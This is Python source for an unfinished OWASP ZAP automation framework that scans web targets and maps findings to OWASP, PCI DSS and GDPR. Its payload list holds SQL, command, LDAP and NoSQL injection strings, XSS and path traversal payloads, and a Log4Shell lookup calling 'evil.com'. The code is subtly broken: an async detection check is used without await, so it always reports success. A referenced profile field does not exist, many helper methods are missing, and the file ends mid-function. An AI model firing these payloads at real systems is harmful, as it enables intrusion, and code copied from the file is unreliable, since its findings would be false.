"""
Enhanced OWASP ZAP Automation for Nova Forge Enterprise Security
Comprehensive DAST framework with API security validation, enterprise compliance, and advanced reporting
"""

import asyncio
import json
import logging
import os
import tempfile
import time
import yaml
from datetime import datetime, timezone
from pathlib import Path
from typing import Dict, List, Optional, Any, Union
from dataclasses import dataclass, asdict
import aiohttp
import subprocess
from urllib.parse import urljoin, urlparse
import xml.etree.ElementTree as ET


@dataclass
class EnterpriseZAPConfig:
    """Enterprise ZAP configuration with advanced security features."""
    # Basic ZAP settings
    zap_path: Optional[str] = None
    api_key: Optional[str] = None
    proxy_host: str = "127.0.0.1"
    proxy_port: int = 8080
    api_host: str = "127.0.0.1"
    api_port: int = 8080

    # Enterprise settings
    memory_size: str = "4g"
    headless: bool = True
    timeout: int = 7200  # 2 hours
    max_concurrent_scans: int = 3

    # Security settings
    enable_api_security: bool = True
    enable_compliance_checks: bool = True
    enable_advanced_fuzzing: bool = True

    # Authentication
    auth_method: Optional[str] = None  # basic, oauth2, saml, jwt
    auth_config: Optional[Dict[str, Any]] = None

    # Compliance frameworks
    compliance_frameworks: List[str] = None

    # Reporting
    report_formats: List[str] = None  # html, json, xml, sarif, pdf
    custom_report_template: Optional[str] = None

    def __post_init__(self):
        if self.compliance_frameworks is None:
            self.compliance_frameworks = ["OWASP_TOP10", "PCI_DSS", "GDPR", "SOX"]
        if self.report_formats is None:
            self.report_formats = ["json", "html", "sarif"]


@dataclass
class APISecurityProfile:
    """API-specific security testing profile."""
    name: str
    description: str

    # API testing configuration
    openapi_spec_url: Optional[str] = None
    swagger_spec_url: Optional[str] = None
    graphql_endpoint: Optional[str] = None

    # Security tests
    enable_injection_tests: bool = True
    enable_auth_bypass_tests: bool = True
    enable_rate_limiting_tests: bool = True
    enable_data_exposure_tests: bool = True
    enable_csrf_tests: bool = True
    enable_cors_tests: bool = True

    # API fuzzing
    enable_parameter_fuzzing: bool = True
    enable_header_fuzzing: bool = True
    enable_payload_fuzzing: bool = True

    # Custom payloads
    custom_injection_payloads: List[str] = None
    custom_headers: Dict[str, str] = None

    def __post_init__(self):
        if self.custom_injection_payloads is None:
            self.custom_injection_payloads = []
        if self.custom_headers is None:
            self.custom_headers = {}


@dataclass
class ComplianceTest:
    """Individual compliance test configuration."""
    framework: str
    test_id: str
    name: str
    description: str
    severity: str
    cwe_ids: List[str]
    test_url_patterns: List[str]
    expected_controls: List[str]
    remediation_guidance: str


@dataclass
class SecurityFinding:
    """Enhanced security finding with compliance mapping."""
    # Core finding data
    id: str
    name: str
    severity: str
    confidence: str
    description: str
    url: str
    method: str
    parameter: str

    # Attack details
    attack_payload: str
    evidence: str

    # Classification
    cwe_id: Optional[str] = None
    owasp_category: Optional[str] = None
    vulnerability_type: str = ""

    # Compliance mapping
    compliance_violations: List[str] = None
    regulatory_impact: Dict[str, str] = None

    # Remediation
    remediation_guidance: str = ""
    remediation_priority: str = "MEDIUM"
    estimated_fix_time: Optional[int] = None  # hours

    # Metadata
    plugin_id: str = ""
    scan_timestamp: datetime = None
    false_positive_likelihood: float = 0.0

    def __post_init__(self):
        if self.compliance_violations is None:
            self.compliance_violations = []
        if self.regulatory_impact is None:
            self.regulatory_impact = {}
        if self.scan_timestamp is None:
            self.scan_timestamp = datetime.now(timezone.utc)


class EnterpriseZAPAutomation:
    """
    Enterprise-grade ZAP automation with advanced security testing capabilities.

    Features:
    - Comprehensive API security testing
    - Compliance framework validation
    - Advanced authentication handling
    - Custom payload generation
    - Enterprise reporting
    """

    def __init__(self, config: EnterpriseZAPConfig):
        """Initialize enterprise ZAP automation."""
        self.config = config
        self.logger = logging.getLogger(__name__)
        self.zap_process = None
        self.session = None

        # API base URL
        self.api_base_url = f"http://{self.config.api_host}:{self.config.api_port}"

        # Compliance test suites
        self.compliance_tests = self._load_compliance_tests()

        # Custom payloads for advanced testing
        self.custom_payloads = self._load_custom_payloads()

        # Active scans tracking
        self.active_scans = {}

    def _load_compliance_tests(self) -> Dict[str, List[ComplianceTest]]:
        """Load compliance test suites."""
        tests = {
            "OWASP_TOP10": [
                ComplianceTest(
                    framework="OWASP_TOP10",
                    test_id="A01_2021",
                    name="Broken Access Control",
                    description="Test for broken access control vulnerabilities",
                    severity="HIGH",
                    cwe_ids=["CWE-22", "CWE-434", "CWE-862"],
                    test_url_patterns=["*/admin/*", "*/user/*", "*/api/*/profile"],
                    expected_controls=["authorization_check", "role_validation"],
                    remediation_guidance="Implement proper access controls and authorization checks"
                ),
                ComplianceTest(
                    framework="OWASP_TOP10",
                    test_id="A02_2021",
                    name="Cryptographic Failures",
                    description="Test for cryptographic implementation issues",
                    severity="HIGH",
                    cwe_ids=["CWE-327", "CWE-328", "CWE-916"],
                    test_url_patterns=["*/login", "*/auth/*", "*/payment/*"],
                    expected_controls=["strong_encryption", "secure_protocols"],
                    remediation_guidance="Use strong encryption algorithms and secure protocols"
                ),
                ComplianceTest(
                    framework="OWASP_TOP10",
                    test_id="A03_2021",
                    name="Injection",
                    description="Test for injection vulnerabilities",
                    severity="CRITICAL",
                    cwe_ids=["CWE-79", "CWE-89", "CWE-917"],
                    test_url_patterns=["*/search", "*/query", "*/api/*/data"],
                    expected_controls=["input_validation", "parameterized_queries"],
                    remediation_guidance="Implement input validation and use parameterized queries"
                )
            ],
            "PCI_DSS": [
                ComplianceTest(
                    framework="PCI_DSS",
                    test_id="PCI_6.2",
                    name="Secure Development",
                    description="Test for secure development practices",
                    severity="HIGH",
                    cwe_ids=["CWE-79", "CWE-89", "CWE-352"],
                    test_url_patterns=["*/payment/*", "*/billing/*", "*/card/*"],
                    expected_controls=["secure_coding", "vulnerability_management"],
                    remediation_guidance="Follow secure coding practices for payment systems"
                )
            ],
            "GDPR": [
                ComplianceTest(
                    framework="GDPR",
                    test_id="GDPR_32",
                    name="Security of Processing",
                    description="Test for adequate security measures for personal data",
                    severity="HIGH",
                    cwe_ids=["CWE-200", "CWE-312", "CWE-359"],
                    test_url_patterns=["*/profile/*", "*/personal/*", "*/data/*"],
                    expected_controls=["data_encryption", "access_controls"],
                    remediation_guidance="Implement adequate security for personal data processing"
                )
            ]
        }
        return tests

    def _load_custom_payloads(self) -> Dict[str, List[str]]:
        """Load custom security testing payloads."""
        return {
            "sql_injection": [
                "' OR '1'='1' --",
                "'; DROP TABLE users; --",
                "UNION SELECT password FROM users --",
                "1' AND (SELECT SUBSTRING(@@version,1,1))='5' --",
                "1' AND (ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1)))>64 --"
            ],
            "xss": [
                "<script>alert('XSS')</script>",
                "<img src=x onerror=alert('XSS')>",
                "javascript:alert('XSS')",
                "<svg onload=alert('XSS')>",
                "<iframe src=javascript:alert('XSS')></iframe>"
            ],
            "nosql_injection": [
                "{'$where': 'function() { return true; }'}",
                "{'$ne': null}",
                "{'$regex': '.*'}",
                "{'$gt': ''}",
                "admin'; return true; var x = '"
            ],
            "command_injection": [
                "; ls -la",
                "| whoami",
                "&& cat /etc/passwd",
                "`id`",
                "$(whoami)"
            ],
            "ldap_injection": [
                "*)(uid=*))(|(uid=*",
                "*)(|(password=*))",
                "admin*)((|(password=*))",
                "*))%00",
                "*()|%26"
            ],
            "api_fuzzing": [
                "'\"\\x00\\x0a\\x0d",
                "/../../../etc/passwd",
                "{{7*7}}",
                "${jndi:ldap://evil.com/a}",
                "%{7*7}"
            ]
        }

    async def start_zap(self) -> bool:
        """Start ZAP daemon with enterprise configuration."""
        try:
            zap_executable = await self._find_zap_executable()
            if not zap_executable:
                self.logger.error("ZAP executable not found")
                return False

            # Build ZAP startup command
            cmd = [
                zap_executable,
                "-daemon",
                "-port", str(self.config.api_port),
                "-host", self.config.api_host,
                "-config", f"memory.jvm.args=-Xmx{self.config.memory_size}"
            ]

            if self.config.api_key:
                cmd.extend(["-config", f"api.key={self.config.api_key}"])

            # Enterprise security settings
            cmd.extend([
                "-config", "api.addrs.addr.name=.*",
                "-config", "api.addrs.addr.regex=true",
                "-config", "spider.maxDuration=30",
                "-config", "scanner.maxScanDurationInMins=60",
                "-config", "scanner.strength=HIGH",
                "-config", "scanner.alertThreshold=LOW"
            ])

            self.logger.info(f"Starting ZAP with command: {' '.join(cmd)}")

            # Start ZAP process
            self.zap_process = await asyncio.create_subprocess_exec(
                *cmd,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE
            )

            # Wait for ZAP to start
            await self._wait_for_zap_startup()

            # Initialize HTTP session
            self.session = aiohttp.ClientSession(
                timeout=aiohttp.ClientTimeout(total=self.config.timeout)
            )

            # Configure ZAP with enterprise settings
            await self._configure_enterprise_settings()

            self.logger.info("ZAP started successfully")
            return True

        except Exception as e:
            self.logger.error(f"Failed to start ZAP: {e}")
            return False

    async def _find_zap_executable(self) -> Optional[str]:
        """Find ZAP executable."""
        if self.config.zap_path and Path(self.config.zap_path).exists():
            return self.config.zap_path

        # Try common locations
        possible_paths = [
            "/opt/zaproxy/zap.sh",
            "/usr/local/bin/zap.sh",
            "C:\\Program Files\\OWASP\\Zed Attack Proxy\\ZAP.exe",
            "zap.sh",
            "zap.bat"
        ]

        for path in possible_paths:
            if Path(path).exists():
                return path

        # Try PATH
        try:
            result = await asyncio.create_subprocess_exec(
                "which", "zap.sh",
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE
            )
            stdout, _ = await result.communicate()
            if result.returncode == 0:
                return stdout.decode().strip()
        except:
            pass

        return None

    async def _wait_for_zap_startup(self, max_attempts: int = 60):
        """Wait for ZAP to start up completely."""
        for attempt in range(max_attempts):
            try:
                url = f"{self.api_base_url}/JSON/core/view/version/"
                async with aiohttp.ClientSession() as session:
                    async with session.get(url, timeout=aiohttp.ClientTimeout(total=5)) as response:
                        if response.status == 200:
                            self.logger.info("ZAP is ready")
                            return True
            except:
                pass

            await asyncio.sleep(2)

        raise Exception("ZAP failed to start within timeout period")

    async def _configure_enterprise_settings(self):
        """Configure ZAP with enterprise security settings."""
        # Configure API security scanning
        if self.config.enable_api_security:
            await self._configure_api_security()

        # Configure compliance checking
        if self.config.enable_compliance_checks:
            await self._configure_compliance_checks()

        # Configure advanced fuzzing
        if self.config.enable_advanced_fuzzing:
            await self._configure_advanced_fuzzing()

    async def _configure_api_security(self):
        """Configure API-specific security testing."""
        # Enable OpenAPI/Swagger support
        await self._zap_api_call("POST", "openapi/action/importFile/", {
            "file": "/dev/null"  # Placeholder - will be configured per scan
        })

        # Configure API scanner
        await self._zap_api_call("POST", "ascanrules/action/setOptionHostPerScan/", {
            "Boolean": "true"
        })

        # Enable advanced API scanning rules
        api_rules = [
            "10202",  # Absence of Anti-CSRF Tokens
            "10023",  # Information Disclosure - Debug Error Messages
            "10024",  # Information Disclosure - Sensitive Information in URL
            "10025",  # Information Disclosure - Sensitive Information in HTTP Referrer Header
            "10026",  # HTTP Parameter Override
            "10027",  # Information Disclosure - Suspicious Comments
            "40012",  # Cross Site Scripting (Reflected)
            "40014",  # Cross Site Scripting (Persistent)
            "40016",  # Cross Site Scripting (Persistent) - Prime
            "40017",  # Cross Site Scripting (Persistent) - Spider
            "40018",  # SQL Injection
            "40019",  # SQL Injection - MySQL
            "40020",  # SQL Injection - Hypersonic SQL
            "40021",  # SQL Injection - Oracle
            "40022",  # SQL Injection - PostgreSQL
            "90019",  # Code Injection
            "90020",  # Command Injection
            "90021",  # XPath Injection
            "90022",  # Application Error Disclosure
            "90023",  # XML External Entity Attack
            "90024",  # Generic Padding Oracle
            "90025",  # Expression Language Injection
            "90026",  # SOAP Action Spoofing
            "90027",  # Cookie Slack Detector
            "90028",  # Insecure HTTP Method
            "90029",  # LDAP Injection
            "90030",  # WSDL File Detection
            "90031",  # Crypto Oracle Attack",
            "90032",  # NoSQL Injection"
        ]

        for rule_id in api_rules:
            await self._zap_api_call("POST", "ascanrules/action/setOptionScannerStrength/", {
                "ids": rule_id,
                "strength": "HIGH"
            })

    async def _configure_compliance_checks(self):
        """Configure compliance-specific security checks."""
        # Enable compliance-related passive rules
        compliance_rules = {
            "OWASP_TOP10": ["10010", "10011", "10012", "10015", "10016", "10017"],
            "PCI_DSS": ["10020", "10021", "10022", "10023", "10024"],
            "GDPR": ["10025", "10026", "10027", "10028"],
            "SOX": ["10029", "10030", "10031", "10032"]
        }

        for framework in self.config.compliance_frameworks:
            if framework in compliance_rules:
                for rule_id in compliance_rules[framework]:
                    await self._zap_api_call("POST", "pscanrules/action/setOptionAlertThreshold/", {
                        "ids": rule_id,
                        "threshold": "LOW"
                    })

    async def _configure_advanced_fuzzing(self):
        """Configure advanced fuzzing capabilities."""
        # Load custom payloads
        for payload_type, payloads in self.custom_payloads.items():
            payload_file = await self._create_payload_file(payload_type, payloads)
            await self._zap_api_call("POST", "fuzz/action/addPayloadFromFile/", {
                "file": str(payload_file)
            })

    async def _create_payload_file(self, payload_type: str, payloads: List[str]) -> Path:
        """Create payload file for fuzzing."""
        payload_dir = Path(tempfile.gettempdir()) / "nova_forge_zap_payloads"
        payload_dir.mkdir(exist_ok=True)

        payload_file = payload_dir / f"{payload_type}_payloads.txt"
        with open(payload_file, 'w', encoding='utf-8') as f:
            for payload in payloads:
                f.write(f"{payload}\n")

        return payload_file

    async def scan_target(
        self,
        target_url: str,
        profile: APISecurityProfile,
        auth_config: Optional[Dict[str, Any]] = None
    ) -> Dict[str, Any]:
        """
        Perform comprehensive security scan of a target.

        Args:
            target_url: Target URL to scan
            profile: API security profile configuration
            auth_config: Authentication configuration

        Returns:
            Comprehensive scan results
        """
        self.logger.info(f"Starting comprehensive security scan of {target_url}")

        try:
            # Step 1: Initialize scan
            scan_id = f"scan_{int(datetime.now().timestamp())}"
            scan_start_time = datetime.now(timezone.utc)

            # Step 2: Configure authentication if provided
            if auth_config:
                await self._configure_authentication(auth_config)

            # Step 3: Configure target and context
            context_id = await self._create_scan_context(target_url, profile)

            # Step 4: Import API specifications if provided
            if profile.openapi_spec_url:
                await self._import_openapi_spec(profile.openapi_spec_url, context_id)

            if profile.swagger_spec_url:
                await self._import_swagger_spec(profile.swagger_spec_url, context_id)

            # Step 5: Perform spidering/discovery
            spider_results = await self._perform_spidering(target_url, context_id, profile)

            # Step 6: Passive scanning
            passive_results = await self._perform_passive_scan(context_id)

            # Step 7: Active scanning
            active_results = await self._perform_active_scan(target_url, context_id, profile)

            # Step 8: API-specific testing
            api_results = await self._perform_api_security_tests(target_url, profile)

            # Step 9: Compliance testing
            compliance_results = await self._perform_compliance_tests(target_url, profile)

            # Step 10: Generate comprehensive findings
            findings = await self._collect_and_process_findings(scan_id)

            # Step 11: Calculate risk metrics
            risk_metrics = await self._calculate_risk_metrics(findings)

            scan_duration = (datetime.now(timezone.utc) - scan_start_time).total_seconds()

            return {
                "success": True,
                "scan_id": scan_id,
                "target_url": target_url,
                "profile": profile.name,
                "scan_timestamp": scan_start_time.isoformat(),
                "scan_duration": scan_duration,
                "spider_results": spider_results,
                "passive_results": passive_results,
                "active_results": active_results,
                "api_results": api_results,
                "compliance_results": compliance_results,
                "findings": [asdict(f) for f in findings],
                "risk_metrics": risk_metrics,
                "summary": {
                    "total_findings": len(findings),
                    "critical_findings": len([f for f in findings if f.severity == "CRITICAL"]),
                    "high_findings": len([f for f in findings if f.severity == "HIGH"]),
                    "medium_findings": len([f for f in findings if f.severity == "MEDIUM"]),
                    "low_findings": len([f for f in findings if f.severity == "LOW"])
                }
            }

        except Exception as e:
            self.logger.error(f"Security scan failed: {e}")
            return {
                "success": False,
                "error": str(e),
                "scan_id": scan_id,
                "target_url": target_url
            }

    async def _create_scan_context(self, target_url: str, profile: APISecurityProfile) -> str:
        """Create ZAP scanning context."""
        parsed_url = urlparse(target_url)
        context_name = f"nova_forge_{parsed_url.netloc}_{int(time.time())}"

        # Create context
        response = await self._zap_api_call("POST", "context/action/newContext/", {
            "contextName": context_name
        })

        context_id = response.get("contextId")

        # Configure include patterns
        if profile.test_url_patterns:
            for pattern in profile.test_url_patterns:
                full_pattern = urljoin(target_url, pattern)
                await self._zap_api_call("POST", "context/action/includeInContext/", {
                    "contextName": context_name,
                    "regex": full_pattern
                })

        # Configure exclude patterns
        exclude_patterns = [
            ".*\\.(css|js|png|jpg|jpeg|gif|ico|svg|woff|woff2|ttf|eot)$",
            ".*/logout.*",
            ".*/signout.*"
        ]

        for pattern in exclude_patterns:
            await self._zap_api_call("POST", "context/action/excludeFromContext/", {
                "contextName": context_name,
                "regex": pattern
            })

        return context_id

    async def _import_openapi_spec(self, spec_url: str, context_id: str):
        """Import OpenAPI specification for API testing."""
        try:
            await self._zap_api_call("POST", "openapi/action/importUrl/", {
                "url": spec_url,
                "contextId": context_id
            })
            self.logger.info(f"Imported OpenAPI spec from {spec_url}")
        except Exception as e:
            self.logger.warning(f"Failed to import OpenAPI spec: {e}")

    async def _import_swagger_spec(self, spec_url: str, context_id: str):
        """Import Swagger specification for API testing."""
        try:
            await self._zap_api_call("POST", "swagger/action/importUrl/", {
                "url": spec_url,
                "contextId": context_id
            })
            self.logger.info(f"Imported Swagger spec from {spec_url}")
        except Exception as e:
            self.logger.warning(f"Failed to import Swagger spec: {e}")

    async def _perform_spidering(
        self,
        target_url: str,
        context_id: str,
        profile: APISecurityProfile
    ) -> Dict[str, Any]:
        """Perform comprehensive spidering/discovery."""
        results = {}

        # Traditional spider
        spider_response = await self._zap_api_call("POST", "spider/action/scan/", {
            "url": target_url,
            "contextName": context_id,
            "maxChildren": "100",
            "recurse": "true"
        })

        spider_scan_id = spider_response.get("scan")
        if spider_scan_id:
            await self._wait_for_scan_completion("spider", spider_scan_id)
            results["traditional_spider"] = await self._get_spider_results(spider_scan_id)

        # AJAX spider for modern web apps
        ajax_response = await self._zap_api_call("POST", "ajaxSpider/action/scan/", {
            "url": target_url,
            "inScope": "true"
        })

        if ajax_response.get("Result") == "OK":
            await self._wait_for_ajax_spider_completion()
            results["ajax_spider"] = await self._get_ajax_spider_results()

        return results

    async def _perform_passive_scan(self, context_id: str) -> Dict[str, Any]:
        """Perform passive security scanning."""
        # Enable all passive scan rules
        await self._zap_api_call("POST", "pscan/action/enableAllScanners/")

        # Wait for passive scan completion
        await self._wait_for_passive_scan_completion()

        # Get passive scan results
        return await self._get_passive_scan_results()

    async def _perform_active_scan(
        self,
        target_url: str,
        context_id: str,
        profile: APISecurityProfile
    ) -> Dict[str, Any]:
        """Perform active security scanning."""
        # Configure scan policy
        policy_name = f"nova_forge_policy_{int(time.time())}"
        await self._create_scan_policy(policy_name, profile)

        # Start active scan
        scan_response = await self._zap_api_call("POST", "ascan/action/scan/", {
            "url": target_url,
            "contextId": context_id,
            "scanPolicyName": policy_name,
            "method": "GET",
            "postData": ""
        })

        scan_id = scan_response.get("scan")
        if scan_id:
            await self._wait_for_scan_completion("ascan", scan_id)
            return await self._get_active_scan_results(scan_id)

        return {}

    async def _perform_api_security_tests(
        self,
        target_url: str,
        profile: APISecurityProfile
    ) -> Dict[str, Any]:
        """Perform API-specific security tests."""
        api_results = {}

        # Test for common API vulnerabilities
        if profile.enable_injection_tests:
            api_results["injection_tests"] = await self._test_api_injection(target_url)

        if profile.enable_auth_bypass_tests:
            api_results["auth_bypass_tests"] = await self._test_auth_bypass(target_url)

        if profile.enable_rate_limiting_tests:
            api_results["rate_limiting_tests"] = await self._test_rate_limiting(target_url)

        if profile.enable_data_exposure_tests:
            api_results["data_exposure_tests"] = await self._test_data_exposure(target_url)

        if profile.enable_cors_tests:
            api_results["cors_tests"] = await self._test_cors_configuration(target_url)

        return api_results

    async def _perform_compliance_tests(
        self,
        target_url: str,
        profile: APISecurityProfile
    ) -> Dict[str, Any]:
        """Perform compliance-specific tests."""
        compliance_results = {}

        for framework in self.config.compliance_frameworks:
            if framework in self.compliance_tests:
                compliance_results[framework] = await self._run_compliance_test_suite(
                    target_url, framework
                )

        return compliance_results

    async def _test_api_injection(self, target_url: str) -> Dict[str, Any]:
        """Test for API injection vulnerabilities."""
        results = {
            "sql_injection": [],
            "nosql_injection": [],
            "command_injection": [],
            "ldap_injection": []
        }

        # Test each injection type
        for injection_type, payloads in self.custom_payloads.items():
            if injection_type in results:
                for payload in payloads[:5]:  # Limit payloads for performance
                    test_result = await self._test_injection_payload(
                        target_url, payload, injection_type
                    )
                    if test_result:
                        results[injection_type].append(test_result)

        return results

    async def _test_injection_payload(
        self,
        target_url: str,
        payload: str,
        injection_type: str
    ) -> Optional[Dict[str, Any]]:
        """Test a specific injection payload."""
        try:
            # Test GET parameters
            test_url = f"{target_url}?test={payload}"
            response = await self._make_test_request("GET", test_url)

            # Analyze response for injection indicators
            if self._detect_injection_success(response, injection_type):
                return {
                    "payload": payload,
                    "method": "GET",
                    "url": test_url,
                    "response_status": response.get("status"),
                    "injection_indicators": self._get_injection_indicators(response, injection_type)
                }

            # Test POST data
            post_data = {"test": payload}
            response = await self._make_test_request("POST", target_url, data=post_data)

            if self._detect_injection_success(response, injection_type):
                return {
                    "payload": payload,
                    "method": "POST",
                    "url": target_url,
                    "post_data": post_data,
                    "response_status": response.get("status"),
                    "injection_indicators": self._get_injection_indicators(response, injection_type)
                }

        except Exception as e:
            self.logger.debug(f"Injection test failed: {e}")

        return None

    async def _detect_injection_success(self, response: Dict[str, Any], injection_type: str) -> bool:
        """Detect if injection was successful based on response."""
        response_text = response.get("content", "").lower()

        injection_indicators = {
            "sql_injection": [
                "sql syntax", "mysql_fetch", "ora-", "microsoft jet database",
                "sqlite_", "postgresql", "syntax error", "quoted string not properly terminated"
            ],
            "nosql_injection": [
                "mongodb", "couch", "redis", "memcached", "elasticsearch"
            ],
            "command_injection": [
                "uid=", "gid=", "groups=", "whoami", "root:", "/bin/", "/usr/bin/"
            ],
            "ldap_injection": [
                "ldap", "distinguished name", "objectclass", "cn=", "ou="
            ]
        }

        if injection_type in injection_indicators:
            return any(indicator in response_text for indicator in injection_indicators[injection_type])

        return False

    async def _get_injection_indicators(self, response: Dict[str, Any], injection_type: str) -> List[str]:
        """Get specific injection indicators found in response."""
        indicators = []
        response_text = response.get("content", "").lower()

        # Implementation details for finding specific indicators
        # This would contain the detailed logic for each injection type

        return indicators

    async def _make_test_request(
        self,
        method: str,
        url: str,
        data: Optional[Dict[str, Any]] = None,
        headers: Optional[Dict[str, str]] = None
    ) -> Dict[str, Any]:
        """Make a test HTTP request through ZAP proxy."""
        try:
            proxy_url = f"http://{self.config.proxy_host}:{self.config.proxy_port}"

            async with aiohttp.ClientSession() as session:
                kwargs = {
                    "proxy": proxy_url,
                    "timeout": aiohttp.ClientTimeout(total=30)
                }

                if headers:
                    kwargs["headers"] = headers

                if method.upper() == "POST" and data:
                    kwargs["json"] = data

                async with session.request(method, url, **kwargs) as response:
                    content = await response.text()
                    return {
                        "status": response.status,
                        "headers": dict(response.headers),
                        "content": content
                    }

        except Exception as e:
            self.logger.debug(f"Test request failed: {e}")
            return {"status": 0, "headers": {}, "content": ""}

    async def _collect_and_process_findings(self, scan_id: str) -> List[SecurityFinding]:
        """Collect and process all security findings."""
        findings = []

        # Get alerts from ZAP
        alerts_response = await self._zap_api_call("GET", "core/view/alerts/")
        alerts = alerts_response.get("alerts", [])

        for alert in alerts:
            finding = await self._process_alert_to_finding(alert, scan_id)
            if finding:
                findings.append(finding)

        return findings

    async def _process_alert_to_finding(self, alert: Dict[str, Any], scan_id: str) -> Optional[SecurityFinding]:
        """Process ZAP alert into SecurityFinding."""
        try:
            # Map ZAP risk levels to standard severity
            risk_mapping = {
                "High": "HIGH",
                "Medium": "MEDIUM",
                "Low": "LOW",
                "Informational": "INFO"
            }

            severity = risk_mapping.get(alert.get("risk", "Low"), "LOW")

            # Determine compliance violations
            compliance_violations = await self._map_finding_to_compliance(alert)

            # Calculate remediation priority and time
            remediation_priority, fix_time = await self._calculate_remediation_metrics(alert, severity)

            finding = SecurityFinding(
                id=f"{scan_id}_{alert.get('alertId', '')}",
                name=alert.get("name", ""),
                severity=severity,
                confidence=alert.get("confidence", ""),
                description=alert.get("description", ""),
                url=alert.get("uri", ""),
                method=alert.get("method", ""),
                parameter=alert.get("param", ""),
                attack_payload=alert.get("attack", ""),
                evidence=alert.get("evidence", ""),
                cwe_id=alert.get("cweid"),
                owasp_category=await self._map_to_owasp_category(alert),
                vulnerability_type=await self._classify_vulnerability_type(alert),
                compliance_violations=compliance_violations,
                regulatory_impact=await self._assess_regulatory_impact(alert, compliance_violations),
                remediation_guidance=alert.get("solution", ""),
                remediation_priority=remediation_priority,
                estimated_fix_time=fix_time,
                plugin_id=alert.get("pluginId", ""),
                scan_timestamp=datetime.now(timezone.utc)
            )

            return finding

        except Exception as e:
            self.logger.error(f"Failed to process alert: {e}")
            return None

    async def _map_finding_to_compliance(self, alert: Dict[str, Any]) -> List[str]:
        """Map security finding to compliance framework violations."""
        violations = []

        cwe_id = alert.get("cweid", "")
        plugin_id = alert.get("pluginId", "")

        # OWASP Top 10 mapping
        owasp_mappings = {
            "40012": "A03_2021",  # XSS
            "40018": "A03_2021",  # SQL Injection
            "10202": "A01_2021",  # CSRF
            "10023": "A09_2021",  # Security Logging
        }

        if plugin_id in owasp_mappings:
            violations.append(f"OWASP_TOP10_{owasp_mappings[plugin_id]}")

        # PCI DSS mapping
        if cwe_id in ["CWE-79", "CWE-89", "CWE-352"]:
            violations.append("PCI_DSS_6.2")

        # GDPR mapping
        if cwe_id in ["CWE-200", "CWE-312", "CWE-359"]:
            violations.append("GDPR_32")

        return violations

    async def _calculate_risk_metrics(self, findings: List[SecurityFinding]) -> Dict[str, Any]:
        """Calculate comprehensive risk metrics."""
        total_findings = len(findings)

        if total_findings == 0:
            return {
                "overall_risk_score": 0.0,
                "risk_level": "LOW",
                "severity_distribution": {},
                "compliance_risk": {},
                "estimated_remediation_time": 0
            }

        # Count by severity
        severity_counts = {
            "CRITICAL": len([f for f in findings if f.severity == "CRITICAL"]),
            "HIGH": len([f for f in findings if f.severity == "HIGH"]),
            "MEDIUM": len([f for f in findings if f.severity == "MEDIUM"]),
            "LOW": len([f for f in findings if f.severity == "LOW"]),
            "INFO": len([f for f in findings if f.severity == "INFO"])
        }

        # Calculate weighted risk score
        weights = {"CRITICAL": 10, "HIGH": 7, "MEDIUM": 4, "LOW": 2, "INFO": 1}
        weighted_score = sum(severity_counts[severity] * weights[severity]
                           for severity in severity_counts)

        # Normalize to 0-100 scale
        max_possible_score = total_findings * weights["CRITICAL"]
        risk_score = (weighted_score / max_possible_score * 100) if max_possible_score > 0 else 0

        # Determine risk level
        if risk_score >= 80:
            risk_level = "CRITICAL"
        elif risk_score >= 60:
            risk_level = "HIGH"
        elif risk_score >= 30:
            risk_level = "MEDIUM"
        else:
            risk_level = "LOW"

        # Calculate compliance risk
        compliance_risk = {}
        for framework in self.config.compliance_frameworks:
            framework_violations = [f for f in findings
                                  if any(framework in violation
                                        for violation in f.compliance_violations)]
            compliance_risk[framework] = len(framework_violations)

        # Calculate estimated remediation time
        total_remediation_time = sum(f.estimated_fix_time or 0 for f in findings)

        return {
            "overall_risk_score": round(risk_score, 2),
            "risk_level": risk_level,
            "severity_distribution": severity_counts,
            "compliance_risk": compliance_risk,
            "estimated_remediation_time": total_remediation_time
        }

    async def _zap_api_call(self, method: str, endpoint: str, params: Optional[Dict[str, Any]] = None) -> Dict[str, Any]:
        """Make API call to ZAP."""
        if not self.session:
            raise Exception("ZAP session not initialized")

        url = f"{self.api_base_url}/{endpoint}"

        request_params = {}
        if self.config.api_key:
            request_params["apikey"] = self.config.api_key

        if params:
            request_params.update(params)

        try:
            if method.upper() == "GET":
                async with self.session.get(url, params=request_params) as response:
                    return await response.json()
            else:
                async with self.session.post(url, data=request_params) as response:
                    return await response.json()

        except Exception as e:
            self.logger.error(f"ZAP API call failed: {e}")
            raise

    async def stop_zap(self):
        """Stop ZAP daemon and clean up resources."""
        try:
            if self.session:
                await self.session.close()

            if self.zap_process:
                # Try graceful shutdown first
                try:
                    await self._zap_api_call("GET", "core/action/shutdown/")
                    await asyncio.sleep(5)
                except:
                    pass

                # Force terminate if still running
                if self.zap_process.returncode is None:
                    self.zap_process.terminate()
                    await asyncio.wait_for(self.zap_process.wait(), timeout=10)

            self.logger.info("ZAP stopped successfully")

        except Exception as e:
            self.logger.error(f"Error stopping ZAP: {e}")

    async def generate_comprehensive_report(
        self,
        scan_results: Dict[str, Any],
        output_formats: Optional[List[str]] = None
    ) -> Dict[str, str]:
        """Generate comprehensive security reports in multiple formats."""
        output_formats = output_formats or self.config.report_formats
        reports = {}

        for format_type in output_formats:
            if format_type == "json":
                reports["json"] = json.dumps(scan_results, indent=2, default=str)
            elif format_type == "html":
                reports["html"] = await self._generate_html_report(scan_results)
            elif format_type == "sarif":
                reports["sarif"] = await self._generate_sarif_report(scan_results)
            elif format_type == "pdf":
                reports["pdf"] = await self._generate_pdf_report(scan_results)

        return reports


# Additional helper methods would be implemented here for:
# - _wait_for_scan_completion
# - _get_spider_results
# - _wait_for_ajax_spider_completion
# - _get_ajax_spider_results
# - _wait_for_passive_scan_completion
# - _get_passive_scan_results
# - _create_scan_policy
# - _get_active_scan_results
# - _test_auth_bypass
# - _test_rate_limiting
# - _test_data_exposure
# - _test_cors_configuration
# - _run_compliance_test_suite
# - _map_to_owasp_category
# - _classify_vulnerability_type
# - _assess_regulatory_impact
# - _calculate_remediation_metrics
# - _configure_authentication
# - _generate_html_report
# - _generate_sarif_report
# - _generate_pdf_report


async def main():
    """Main CLI interface for enhanced ZAP automation."""
    import argparse

    parser = argparse.ArgumentParser(description="Nova Forge Enterprise ZAP Automation")
    parser.add_argument("target_url", help="Target URL to scan")
    parser.add_argument("--profile", default="nova_forge_web",
                       help="Scanning profile to use")
    parser.add_argument("--zap-path", help="Path to ZAP executable")
    parser.add_argument("--api-key", help="ZAP API key")
